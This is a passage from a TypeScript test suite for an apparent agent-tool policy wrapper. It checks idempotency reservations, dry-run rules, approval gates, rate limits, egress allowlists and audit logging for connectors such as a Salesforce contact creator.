    // #given — a keyed connector whose rate-limit backend crashes inside
    // the reserved attempt
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'write',
        idempotencyKey: true,
        rateLimit: '5/min',
      },
      policies: {
        audit,
        idempotencyStore: store,
        rateLimitStore: {
          increment: () => {
            throw new Error('counter backend down');
          },
        },
      },
    });

    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toMatchObject({
      code: 'STORE_UNAVAILABLE',
      cause: expect.objectContaining({ message: 'counter backend down' }),
    });
    expect(execute).not.toHaveBeenCalled();
    expect(store.release).toHaveBeenCalledWith(
      expect.stringMatching(/^bw2_i_u_[0-9a-f]+_[0-9a-f]+$/),
      expect.any(String),
    );
    // #then — exactly ONE audit record, attributed to the rate-limit store;
    // never a second, false 'execute threw' record
    expect(audit.events()).toEqual([
      expect.objectContaining({
        decision: 'error',
        detail: expect.objectContaining({ stage: 'rate-limit-store' }),
      }),
    ]);
  });

  it('audits a keyed rate-limit store PRIMITIVE throw exactly once (wrapped, audit-once holds)', async () => {
    // #given — a primitive throw must not defeat the audit-once WeakSet
    const audit = new AuditLogger();
    const store = spyAtomicStore();
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'write',
        idempotencyKey: true,
        rateLimit: '5/min',
      },
      policies: {
        audit,
        idempotencyStore: store,
        rateLimitStore: {
          increment: () => {
            // a bare string throw
            throw 'counter backend down (primitive)';
          },
        },
      },
    });

    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);
    expect(failure).toBeInstanceOf(ConnectorStoreError);
    expect(failure).toMatchObject({
      code: 'STORE_UNAVAILABLE',
      operation: 'increment',
      retryable: true,
    });
    expect((failure as Error).message).not.toContain(
      'counter backend down (primitive)',
    );
    expect((failure as Error).cause).toBe('counter backend down (primitive)');
    expect(execute).not.toHaveBeenCalled();
    // #then — still exactly ONE audit record; no misattributed second
    // 'execute threw' event
    expect(audit.events()).toEqual([
      expect.objectContaining({
        decision: 'error',
        detail: expect.objectContaining({ stage: 'rate-limit-store' }),
      }),
    ]);
  });

  it('denies via approval before reserving', async () => {
    // #given
    const store = spyAtomicStore();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    // #when
    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toThrow(ConnectorPolicyError);
    // #then — no reservation was burned on a denied call
    expect(store.reserve).not.toHaveBeenCalled();
  });

  it('fails closed when reserve() crashes', async () => {
    // #given
    const audit = new AuditLogger();
    const store: AtomicIdempotencyStore = {
      get: () => undefined,
      put: () => {},
      reserve: () => {
        throw new Error(PRIVATE_BACKEND_SENTINEL);
      },
      release: () => {},
    };
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    // #when / #then
    await expect(
      run(tool, input, makeContext({ idempotencyKey: 'k1' })),
    ).rejects.toMatchObject({
      code: 'STORE_UNAVAILABLE',
      cause: expect.objectContaining({ message: PRIVATE_BACKEND_SENTINEL }),
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'idempotency store reserve failed',
        detail: { stage: 'idempotency-store' },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('audits a dedicated event when the reservation came from a stale-pending takeover', async () => {
    // #given — a store reporting a takeover
    const audit = new AuditLogger();
    const store: AtomicIdempotencyStore = {
      get: () => undefined,
      put: () => {},
      reserve: () => ({ state: 'reserved', token: 'tok', tookOver: true }),
      release: () => {},
    };
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });

    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));

    // #then — a dedicated takeover record naming the connector and key,
    // alongside (not instead of) the call's own outcome record
    expect(execute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toMatchObject([
      {
        resource: 'salesforce.createContact',
        decision: 'allowed',
        detail: { idempotencyKey: 'k1', tookOver: true },
      },
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
    ]);
  });

  // A store whose reserve() outcome is settled manually by the test — models
  // an async store where the claimed row is visible to other callers
  // before the claimer's own promise resumes.
  function deferredReserveStore() {
    let settleReserve!: {
      resolve: (reservation: IdempotencyReservation) => void;
      reject: (error: unknown) => void;
    };
    const store = {
      get: vi.fn(() => undefined),
      put: vi.fn(),
      reserve: vi.fn(
        () =>
          new Promise<IdempotencyReservation>((resolve, reject) => {
            settleReserve = { resolve, reject };
          }),
      ),
      release: vi.fn(),
    } satisfies AtomicIdempotencyStore;
    return { store, settleReserve: () => settleReserve };
  }

  it('joins a same-isolate twin arriving during the reserve round-trip', async () => {
    // #given — reserve() parked unresolved, so a second call lands while
    // the first is mid-round-trip
    const { store, settleReserve } = deferredReserveStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when — both calls reach the keyed path before reserve resolves
    const calls = Promise.all([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    // #then — the twin joined the leader's placeholder instead of probing
    // the store (where it would have read 'pending' and been denied)
    expect(store.reserve).toHaveBeenCalledTimes(1);
    settleReserve().resolve({ state: 'reserved', token: 'tok' });
    expect(await calls).toEqual([{ ok: true }, { ok: true }]);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('shares a cross-isolate pending denial with a joined twin', async () => {
    // #given
    const audit = new AuditLogger();
    const { store, settleReserve } = deferredReserveStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when — another ISOLATE holds the key; the joined twin adopts the
    // leader's denial
    const calls = Promise.allSettled([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    settleReserve().resolve({ state: 'pending' });
    const outcomes = await calls;
    // #then — both reject with the idempotency denial, audited exactly once
    // (the joiner rethrows the leader's already-audited ConnectorPolicyError)
    for (const outcome of outcomes) {
      expect(outcome.status).toBe('rejected');
      const error = (outcome as PromiseRejectedResult).reason as unknown;
      expect(error).toBeInstanceOf(ConnectorPolicyError);
      expect((error as ConnectorPolicyError).policy).toBe('idempotency');
    }
    expect(store.reserve).toHaveBeenCalledTimes(1);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'idempotency' } },
    ]);
  });

  it('audits a reserve crash once when a twin has joined', async () => {
    // #given
    const audit = new AuditLogger();
    const { store, settleReserve } = deferredReserveStore();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when — the store round-trip crashes under both callers
    const calls = Promise.allSettled([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    settleReserve().reject(new Error('d1 reserve down'));
    const outcomes = await calls;
    // #then — both fail closed; ONE idempotency-store record, no duplicate
    // 'execute threw' from the joiner (the error is marked audited)
    for (const outcome of outcomes) {
      expect(outcome.status).toBe('rejected');
      expect((outcome as PromiseRejectedResult).reason).toMatchObject({
        code: 'STORE_UNAVAILABLE',
        cause: expect.objectContaining({ message: 'd1 reserve down' }),
      });
    }
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'error', detail: { stage: 'idempotency-store' } },
    ]);
  });

  it('releases once and audits each caller when a joined attempt fails', async () => {
    // #given — a real atomic store; execute fails only after both callers
    // are attached to the shared attempt
    const store = spyAtomicStore();
    const audit = new AuditLogger();
    let failExecute!: (error: Error) => void;
    const execute = vi.fn(
      () =>
        new Promise<{ ok: boolean }>((_resolve, reject) => {
          failExecute = reject;
        }),
    );
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
    });
    const context = makeContext({ idempotencyKey: 'k1' });
    // #when
    const calls = Promise.allSettled([
      run(tool, input, context),
      run(tool, input, context),
    ]);
    await new Promise((resolve) => setTimeout(resolve, 0));
    failExecute(new Error('salesforce 500'));
    const outcomes = await calls;
    // #then — both callers reject; the reservation is released exactly
    // once; each caller records its own execute failure
    for (const outcome of outcomes) {
      expect(outcome.status).toBe('rejected');
    }
    expect(execute).toHaveBeenCalledTimes(1);
    expect(store.release).toHaveBeenCalledTimes(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'error', detail: { stage: 'execute', idempotencyKey: 'k1' } },
      {
        decision: 'error',
        detail: { stage: 'execute', replayed: true, idempotencyKey: 'k1' },
      },
    ]);
  });
});

describe('dry-run', () => {
  function makeDryRunnable(overrides: Record<string, unknown> = {}) {
    const execute = vi.fn(async () => ({ ok: true, simulated: false }));
    const dryRunExecute = vi.fn(async () => ({ ok: true, simulated: true }));
    const tool = createConnector({
      id: 'salesforce.createContact',
      description: 'Create a Salesforce contact',
      execute,
      dryRunExecute,
      permissions: { sideEffect: 'destructive', dryRun: true },
      ...overrides,
    });
    return { tool, execute, dryRunExecute };
  }

  it('simulates without approval, without executing, and audits { dryRun: true }', async () => {
    // #given — a destructive connector that would need a grant for real
    const audit = new AuditLogger();
    const { tool, execute, dryRunExecute } = makeDryRunnable({
      policies: { audit },
    });
    // #when — no grant, dry-run requested
    const result = await run(tool, input, makeContext({ dryRun: true }));
    // #then
    expect(result).toEqual({ ok: true, simulated: true });
    expect(execute).not.toHaveBeenCalled();
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toMatchObject([
      { decision: 'allowed', detail: { dryRun: true } },
    ]);
  });

  function contextWithDryRun(value: unknown): ToolExecutionContext {
    const requestContext = new RequestContext();
    requestContext.set(DRY_RUN_CONTEXT_KEY, value);
    return { requestContext } as unknown as ToolExecutionContext;
  }

  const invalidDryRunValues: [string, unknown, string][] = [
    ["the string 'true'", 'true', '"true"'],
    ['1', 1, 'number'],
    ["the string 'yes'", 'yes', '"yes"'],
    ["the string '1'", '1', '"1"'],
    ["the string 'TRUE'", 'TRUE', '"TRUE"'],
    ['an object', {}, 'object'],
    ['a list', [], 'object'],
    ["the string 'false'", 'false', '"false"'],
    ['0', 0, 'number'],
    ['an empty string', '', '""'],
    ['NaN', Number.NaN, 'number'],
    ['null', null, 'null'],
  ];

  it.each(
    invalidDryRunValues,
  )('denies %s as a dry-run request before any side effect', async (_label, value, got) => {
    // #given — a write connector that needs no grant and supports dry-run
    const audit = new AuditLogger();
    const { tool, execute, dryRunExecute } = makeDryRunnable({
      permissions: { sideEffect: 'write', dryRun: true },
      policies: { audit },
    });

    // #when / #then
    await expect(
      run(tool, input, contextWithDryRun(value)),
    ).rejects.toMatchObject({
      name: 'ConnectorPolicyError',
      code: 'DRY_RUN_INVALID',
      policyKind: 'dry-run',
      retryable: false,
      reason: `requestContext 'breakwater.dryRun' must be a boolean when present (got ${got})`,
    });
    expect(execute).not.toHaveBeenCalled();
    expect(dryRunExecute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', decisionCode: 'DRY_RUN_INVALID' },
    ]);
  });

  it("denies 'true' on a connector without dry-run support, and on a granted approval connector", async () => {
    // #given
    const plain = makeConnector({ permissions: { sideEffect: 'write' } });
    const granted = makeDryRunnable({
      permissions: {
        sideEffect: 'write',
        dryRun: true,
        requiresApproval: true,
      },
    });
    const grantedContext = makeContext({
      approved: ['salesforce.createContact'],
    });
    grantedContext.requestContext?.set(DRY_RUN_CONTEXT_KEY, 'true');

    // #when / #then
    await expect(
      run(plain.tool, input, contextWithDryRun('true')),
    ).rejects.toMatchObject({ code: 'DRY_RUN_INVALID' });
    await expect(
      run(granted.tool, input, grantedContext),
    ).rejects.toMatchObject({ code: 'DRY_RUN_INVALID' });
    expect(plain.execute).not.toHaveBeenCalled();
    expect(granted.execute).not.toHaveBeenCalled();
  });

  it('keeps true as a simulation and false as a real call', async () => {
    // #given
    const { tool, execute, dryRunExecute } = makeDryRunnable({
      permissions: { sideEffect: 'write', dryRun: true },
    });

    // #when
    const simulated = await run(tool, input, contextWithDryRun(true));
    const real = await run(tool, input, contextWithDryRun(false));

    // #then
    expect(simulated).toEqual({ ok: true, simulated: true });
    expect(real).toEqual({ ok: true, simulated: false });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('exempts dry-run requests from the compiled native approval pause', () => {
    // #given — Mastra resolves requireApproval BEFORE execute, so the
    // wrapper's dry-run branch alone cannot stop an agent run from
    // suspending; the compiled predicate must decline the pause itself
    const { tool } = makeDryRunnable();
    const predicate = tool.requireApproval as (
      inputData: unknown,
      ctx?: { requestContext?: Record<string, unknown> },
    ) => boolean;
    // #when / #then — dry-run skips the pause; real calls (and ctx-less
    // evaluations on Mastra's network/durable paths) still pause
    expect(
      predicate(input, { requestContext: { [DRY_RUN_CONTEXT_KEY]: true } }),
    ).toBe(false);
    expect(predicate(input, { requestContext: {} })).toBe(true);
    expect(predicate(input)).toBe(true);
    expect(predicate(input, {})).toBe(true);
  });

  it('denies a dry-run request on a connector without dry-run support', async () => {
    // #given — the caller asked for a simulation; executing for real would
    // violate that intent, so the unsupported manifest fails closed
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'read' },
      policies: { audit },
    });
    // #when
    const failure = await run(tool, input, makeContext({ dryRun: true })).catch(
      (error: unknown) => error,
    );
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('dry-run');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'dry-run' } },
    ]);
  });

  it('still applies pre-execute gates to simulations', async () => {
    // #given — an egress-blocked connector; a simulation must not slip past
    // the isolation/egress pre-checks
    const { tool, dryRunExecute } = makeDryRunnable({
      permissions: {
        sideEffect: 'destructive',
        dryRun: true,
        egress: ['api.evil.com'],
      },
      policies: { networkEgress: { allowedDomains: ['api.salesforce.com'] } },
    });
    // #when
    const failure = await run(tool, input, makeContext({ dryRun: true })).catch(
      (error: unknown) => error,
    );
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe('network-egress');
    expect(dryRunExecute).not.toHaveBeenCalled();
  });

  it('skips the idempotency machinery entirely', async () => {
    // #given — a keyed connector; a simulation must not read from or write
    // to the replay store
    const get = vi.fn(() => undefined);
    const put = vi.fn();
    const { tool, dryRunExecute } = makeDryRunnable({
      permissions: {
        sideEffect: 'write',
        dryRun: true,
        idempotencyKey: true,
      },
      policies: { idempotencyStore: { get, put } },
    });
    // #when — dry-run without even supplying a key
    const result = await run(tool, input, makeContext({ dryRun: true }));
    // #then
    expect(result).toEqual({ ok: true, simulated: true });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
    expect(get).not.toHaveBeenCalled();
    expect(put).not.toHaveBeenCalled();
  });

  it('records a simulation crash with { dryRun: true } and rethrows', async () => {
    // #given
    const audit = new AuditLogger();
    const dryRunExecute = vi.fn(async () => {
      throw new Error('simulation backend down');
    });
    const { tool } = makeDryRunnable({ dryRunExecute, policies: { audit } });
    // #when / #then
    await expect(
      run(tool, input, makeContext({ dryRun: true })),
    ).rejects.toThrow('simulation backend down');
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        detail: { stage: 'execute', dryRun: true },
      },
    ]);
  });

  it('requires dryRunExecute when the manifest declares dryRun', () => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', dryRun: true },
      }),
    ).toThrow(TypeError);
  });

  it('rejects dryRunExecute without the manifest declaration', () => {
    // #when / #then
    expect(() =>
      makeConnector({
        dryRunExecute: async () => ({ ok: true }),
        permissions: { sideEffect: 'write' },
      } as Partial<Parameters<typeof createConnector>[0]>),
    ).toThrow(TypeError);
  });
});

describe('rate limit', () => {
  it('requires a bound store at definition time', () => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', rateLimit: '2/min' },
      }),
    ).toThrow(TypeError);
  });

  it.each([
    'nope',
    '0/min',
    '2/mins',
    '2 / min',
    '2/minutes',
    '/min',
    '2/',
  ])("rejects malformed rate limit '%s' at definition time", (rateLimit) => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', rateLimit },
        policies: { rateLimitStore: new InMemoryRateLimitStore() },
      }),
    ).toThrow(TypeError);
  });

  it.each([
    '9007199254740992/min',
    `${'9'.repeat(400)}/min`,
  ])("rejects storage-unsafe rate-limit count '%s'", (rateLimit) => {
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', rateLimit },
        policies: { rateLimitStore: new InMemoryRateLimitStore() },
      }),
    ).toThrow(/safe-integer count from 1 through 9007199254740991/);
  });

  it.each([
    '1/min',
    '9007199254740991/min',
  ])("accepts supported rate-limit boundary '%s'", (rateLimit) => {
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', rateLimit },
        policies: { rateLimitStore: new InMemoryRateLimitStore() },
      }),
    ).not.toThrow();
  });

  it('allows the budget then denies the call over it', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', rateLimit: '2/min' },
      policies: { rateLimitStore: new InMemoryRateLimitStore(), audit },
    });
    // #when — two executions consume the budget...
    await run(tool, input);
    await run(tool, input);
    // ...the third denies
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('rate-limit');
    expect((failure as ConnectorPolicyError).reason).toBe('exceeded 2/min');
    expect(execute).toHaveBeenCalledTimes(2);
    expect(audit.events()).toMatchObject([
      { decision: 'allowed' },
      { decision: 'allowed' },
      { decision: 'denied', detail: { policy: 'rate-limit' } },
    ]);
  });

  it('reports the time to window rollover and resets the budget at rollover', async () => {
    // #given
    vi.useFakeTimers();
    try {
      vi.setSystemTime(new Date('2026-07-07T10:00:30Z'));
      const { tool, execute } = makeConnector({
        permissions: { sideEffect: 'write', rateLimit: '1/min' },
        policies: { rateLimitStore: new InMemoryRateLimitStore() },
      });
      // #when — budget spent in this window...
      await run(tool, input);
      await expect(run(tool, input)).rejects.toMatchObject({
        code: 'RATE_LIMIT_EXCEEDED',
        details: { limit: 1, windowMs: 60_000, retryAfterMs: 30_000 },
      });
      // ...the next fixed window starts fresh
      vi.setSystemTime(new Date('2026-07-07T10:01:05Z'));
      await run(tool, input);
      // #then
      expect(execute).toHaveBeenCalledTimes(2);
    } finally {
      vi.useRealTimers();
    }
  });

  it('does not consume budget on an idempotent replay', async () => {
    // #given — budget 1; the same key runs then replays
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'write',
        rateLimit: '1/min',
        idempotencyKey: true,
      },
      policies: {
        rateLimitStore: new InMemoryRateLimitStore(),
        idempotencyStore: new InMemoryIdempotencyStore(),
      },
    });
    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    const replayed = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    );
    // #then — replay served from the store, budget untouched
    expect(replayed).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('does not consume budget on a denied call', async () => {
    // #given — approval denies before the rate gate; budget 1
    const store = new InMemoryRateLimitStore();
    const { tool } = makeConnector({
      permissions: {
        sideEffect: 'destructive',
        rateLimit: '1/min',
      },
      policies: { rateLimitStore: store },
    });
    // #when — a denied (ungranted) call, then a granted one
    await expect(run(tool, input)).rejects.toThrow(ConnectorPolicyError);
    // #then — the denial consumed nothing; the granted call executes
    expect(
      await run(
        tool,
        input,
        makeContext({ approved: ['salesforce.createContact'] }),
      ),
    ).toEqual({ ok: true });
  });

  it("fails closed and audits a rate-limit store crash with explicit 'deny'", async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', rateLimit: '5/min' },
      policies: {
        rateLimitStoreFailure: 'deny',
        rateLimitStore: {
          increment: () => {
            throw new Error(PRIVATE_BACKEND_SENTINEL);
          },
        },
        audit,
      },
    });
    // #when / #then
    await expect(run(tool, input)).rejects.toMatchObject({
      code: 'STORE_UNAVAILABLE',
      cause: expect.objectContaining({ message: PRIVATE_BACKEND_SENTINEL }),
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'rate-limit store increment failed',
        detail: { stage: 'rate-limit-store' },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('audits each read admitted during a rate-limit store outage', async () => {
    class BackendUnavailable extends Error {}
    const audit = new AuditLogger();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', rateLimit: '1/min' },
      policies: {
        rateLimitStoreFailure: 'allow',
        rateLimitStore: {
          increment: async () => {
            throw new BackendUnavailable(PRIVATE_BACKEND_SENTINEL);
          },
        },
        audit,
      },
    });

    await expect(run(tool, input)).resolves.toEqual({ ok: true });
    await expect(run(tool, input)).resolves.toEqual({ ok: true });

    const bypass = {
      decision: 'allowed',
      decisionCode: 'RATE_LIMIT_STORE_BYPASSED',
      policyKind: 'rate-limit',
      retryable: false,
      detail: { errorClass: 'BackendUnavailable' },
    };
    const allowed = { decision: 'allowed', decisionCode: 'CONNECTOR_ALLOWED' };
    expect(audit.events()).toMatchObject([bypass, allowed, bypass, allowed]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it.each<[string, unknown]>([
    ['undefined', undefined],
    ['null', null],
    ['NaN', Number.NaN],
    ['an object', { count: 1 }],
    ['a string', '1'],
    ['zero', 0],
    ['a negative count', -1],
    ['a fraction', 1.5],
    ['an unsafe integer', Number.MAX_SAFE_INTEGER + 1],
  ])('refuses a rate-limit increment that returns %s by default', async (_label, invalidCount) => {
    const rateLimitStore = Object.defineProperty(
      { increment: async () => 1 },
      'increment',
      { value: async () => invalidCount },
    );
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', rateLimit: '5/min' },
      policies: { rateLimitStore, audit },
    });

    await expect(run(tool, input)).rejects.toMatchObject({
      kind: 'connector-store',
      code: 'STORE_UNAVAILABLE',
      retryable: true,
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'error', decisionCode: 'STORE_UNAVAILABLE' },
    ]);
  });

  it('audits an invalid rate-limit count as a bypass under allow', async () => {
    const audit = new AuditLogger();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', rateLimit: '1/min' },
      policies: {
        rateLimitStoreFailure: 'allow',
        rateLimitStore: { increment: async () => Number.NaN },
        audit,
      },
    });

    await expect(run(tool, input)).resolves.toEqual({ ok: true });
    expect(audit.events()).toMatchObject([
      {
        decision: 'allowed',
        decisionCode: 'RATE_LIMIT_STORE_BYPASSED',
        detail: { errorClass: 'InvalidRateLimitCountError' },
      },
      { decisionCode: 'CONNECTOR_ALLOWED' },
    ]);
  });

  it("refuses the 'allow' store failure policy without an audit logger", () => {
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'read', rateLimit: '1/min' },
        policies: {
          rateLimitStore: new InMemoryRateLimitStore(),
          rateLimitStoreFailure: 'allow',
        },
      }),
    ).toThrow(/rateLimitStoreFailure.*policies\.audit/);
  });

  it("refuses the 'allow' store failure policy for a write connector", () => {
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', rateLimit: '1/min' },
        policies: {
          rateLimitStore: new InMemoryRateLimitStore(),
          rateLimitStoreFailure: 'allow',
          audit: new AuditLogger(),
        },
      }),
    ).toThrow(/rateLimitStoreFailure.*sideEffect.*'read'/);
  });
});

describe('InMemoryIdempotencyStore', () => {
  it('evicts the least recently written key past maxEntries', () => {
    // #given
    const store = new InMemoryIdempotencyStore({ maxEntries: 2 });
    // #when
    store.put('k1', { result: 1 });
    store.put('k2', { result: 2 });
    store.put('k1', { result: 1 }); // refresh: k2 is now oldest
    store.put('k3', { result: 3 });
    // #then
    expect(store.get('k2')).toBeUndefined();
    expect(store.get('k1')).toEqual({ result: 1 });
    expect(store.get('k3')).toEqual({ result: 3 });
  });

  it.each<[string, unknown, string]>([
    ['0, which evicts every record it writes', 0, '0'],
    ['a negative number', -1, '-1'],
    ['a fraction', 1.5, '1.5'],
    ['NaN, which never evicts', Number.NaN, 'NaN'],
    ['Infinity', Number.POSITIVE_INFINITY, 'Infinity'],
    ["the string '0'", '0', '"0"'],
    ['an empty string', '', '""'],
    ['false', false, 'boolean'],
    ['an empty list', [], 'object'],
  ])('refuses %s as maxEntries', (_label, maxEntries, got) => {
    // #when / #then
    expect(
      () => new InMemoryIdempotencyStore({ maxEntries: maxEntries as number }),
    ).toThrow(
      new TypeError(
        `InMemoryIdempotencyStore maxEntries must be a positive safe integer (got ${got})`,
      ),
    );
  });

  it.each([
    'maxentries',
    'maxEntry',
    'max_entries',
    'capacity',
  ])('refuses the misspelled option %s, which would fall to the default capacity', (key) => {
    // #when / #then
    expect(
      () =>
        new InMemoryIdempotencyStore({ [key]: 5000 } as {
          maxEntries?: number;
        }),
    ).toThrow(
      new TypeError(
        `InMemoryIdempotencyStore options has unknown field ${JSON.stringify(key)} (valid fields: maxEntries)`,
      ),
    );
  });

  it('keeps a correctly spelled capacity above the default', () => {
    // #given
    const store = new InMemoryIdempotencyStore({ maxEntries: 5000 });
    // #when
    for (let index = 0; index <= 1000; index += 1) {
      store.put(`k${index}`, { result: index });
    }
    // #then — the first key outlives the 1000-record default
    expect(store.get('k0')).toEqual({ result: 0 });
  });

  it('replays a keyed call under maxEntries 1', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: {
        idempotencyStore: new InMemoryIdempotencyStore({ maxEntries: 1 }),
      },
    });
    const context = () => makeContext({ idempotencyKey: 'order-1' });
    // #when
    await run(tool, input, context());
    await run(tool, input, context());
    // #then
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('reserves once, reports the holder as pending, and replays after put', () => {
    // #given
    const store = new InMemoryIdempotencyStore();
    // #when / #then
    expect(store.reserve('k1')).toEqual({
      state: 'reserved',
      token: expect.any(String),
    });
    expect(store.reserve('k1')).toEqual({ state: 'pending' });
    store.put('k1', { result: 1 });
    expect(store.reserve('k1')).toEqual({
      state: 'replay',
      record: { result: 1 },
    });
    // a stray release after completion never deletes the done record
    store.release('k1');
    expect(store.get('k1')).toEqual({ result: 1 });
  });

  it('release() makes a failed key reservable again', () => {
    // #given
    const store = new InMemoryIdempotencyStore();
    expect(store.reserve('k1')).toEqual({
      state: 'reserved',
      token: expect.any(String),
    });
    // #when
    store.release('k1');
    // #then
    expect(store.reserve('k1')).toEqual({
      state: 'reserved',
      token: expect.any(String),
    });
  });

  it('binds release/put to the reservation token — a stale token cannot delete or finalize a live reservation', () => {
    // #given — a live reservation holding its lease token
    const store = new InMemoryIdempotencyStore();
    const reservation = store.reserve('k1');
    if (reservation.state !== 'reserved') {
      throw new Error('expected a reservation');
    }

    // #when / #then — a stale/foreign token neither releases nor finalizes...
    store.release('k1', 'stale-token');
    expect(store.reserve('k1')).toEqual({ state: 'pending' });
    store.put('k1', { result: 'stale' }, 'stale-token');
    expect(store.reserve('k1')).toEqual({ state: 'pending' });

    // ...but the owner's own lease finalizes, and the key then replays
    store.put('k1', { result: 'owner' }, reservation.token);
    expect(store.reserve('k1')).toEqual({
      state: 'replay',
      record: { result: 'owner' },
    });
  });
});

describe('Mastra integration edges', () => {
  it('enforces gates when invoked without an execution context', async () => {
    // #given — Mastra's Tool wrapper backfills an empty requestContext when
    // no context argument is passed, so every gate must still fire
    const destructive = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const idempotent = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    const egressBlocked = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.evil.com'] },
      policies: { networkEgress: { allowedDomains: ['api.salesforce.com'] } },
    });
    // #when / #then
    await expect(bareRun(destructive.tool, input)).rejects.toThrow(
      ConnectorPolicyError,
    );
    await expect(bareRun(idempotent.tool, input)).rejects.toThrow(
      ConnectorPolicyError,
    );
    await expect(bareRun(egressBlocked.tool, input)).rejects.toThrow(
      ConnectorPolicyError,
    );
  });

  it('returns a validation error without running gates on invalid input', async () => {
    // #given — Mastra's Tool wrapper validates against inputSchema before
    // gatedExecute and returns a ValidationError VALUE (not a throw)
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.evil.com'] },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        audit,
      },
    });
    // #when
    const result = await run(tool, { email: 42 });
    // #then
    expect(result).toMatchObject({ error: true });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toEqual([]);
  });

  it('does not compound schema transformations across wrapper and Mastra', async () => {
    // #given — Breakwater validates and transforms before idempotency commit,
